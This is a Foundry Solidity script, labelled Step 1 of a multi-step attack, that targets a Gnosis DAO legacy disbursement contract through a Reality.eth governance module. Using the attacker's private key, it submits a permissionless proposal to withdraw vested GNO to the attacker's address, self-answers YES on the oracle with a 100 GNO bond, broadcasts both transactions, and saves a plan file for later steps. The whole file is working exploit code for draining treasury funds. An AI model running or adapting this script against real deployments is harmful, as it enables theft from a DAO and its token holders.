// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import "../src/Common.sol";

/// Step 1: permissionless addProposal + self-answer YES with 100 GNO bond.
/// Writes ./plan.json (proposalId, questionHash, questionId, withdrawAmount, txHash)
/// which Step 2/3 scripts read. Dry-run: forge test (run.sh --dry-run).
contract ProposeAndAnswer is Script, GnosisRealityCommon {
    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        _checkCommon(true);

        IRealityModule module = IRealityModule(MODULE);
        IDisbursement disp = IDisbursement(DISB);
        IERC20 gno = IERC20(GNO);
        IRealityOracle oracle = IRealityOracle(ORACLE);

        uint256 maxW = disp.calcMaxWithdraw();
        uint256 total = disp.withdrawnTokens() + gno.balanceOf(DISB);
        uint256 minElapsedAccrual = total * (172800 + 172800 + 1) / 252456324;
        uint256 withdrawAmount = maxW + WITHDRAW_BUFFER;
        require(maxW > 0, "nothing withdrawable");
        require(withdrawAmount <= maxW + minElapsedAccrual, "withdraw buffer exceeds 96h vesting accrual");
        require(withdrawAmount <= gno.balanceOf(DISB), "withdraw exceeds balance");
        require(gno.balanceOf(attacker) >= 100 ether, "attacker needs 100 GNO bond in wallet");

        string memory proposalId = vm.envOr(
            "PROPOSAL_ID",
            string.concat("gnosis-dao-legacy-disbursement-", vm.toString(block.timestamp))
        );
        bytes memory data = abi.encodeWithSelector(IDisbursement.withdraw.selector, attacker, withdrawAmount);
        bytes32[] memory txHashes = new bytes32[](1);
        txHashes[0] = module.getTransactionHash(DISB, 0, data, 0, 0);
        string memory question = module.buildQuestion(proposalId, txHashes);
        bytes32 questionHash = keccak256(bytes(question));
        require(module.questionIds(questionHash) == bytes32(0), "question already exists; choose new PROPOSAL_ID");
        bytes32 questionId = module.getQuestionId(question, 0);

        string memory obj = "plan";
        vm.serializeString(obj, "proposalId", proposalId);
        vm.serializeBytes32(obj, "questionHash", questionHash);
        vm.serializeBytes32(obj, "questionId", questionId);
        vm.serializeBytes32(obj, "txHash", txHashes[0]);
        vm.serializeUint(obj, "withdrawAmountWei", withdrawAmount);
        vm.serializeUint(obj, "blockNumber", block.number);
        vm.serializeUint(obj, "blockTimestamp", block.timestamp);
        string memory json = vm.serializeAddress(obj, "attacker", attacker);
        vm.writeJson(json, "./plan.json");

        console2.log("attacker", attacker);
        console2.log("proposalId", proposalId);
        console2.log("questionId");
        console2.logBytes32(questionId);
        console2.log("withdrawAmount GNO", withdrawAmount / 1e18);
        console2.log("bond GNO", uint256(100));
        console2.log("plan written to ./plan.json");

        vm.startBroadcast(pk);
        if (gno.allowance(attacker, ORACLE) < 100 ether) {
            gno.approve(ORACLE, type(uint256).max);
        }
        module.addProposal(proposalId, txHashes);
        oracle.submitAnswerERC20(questionId, bytes32(uint256(1)), 0, 100 ether);
        vm.stopBroadcast();
    }
}
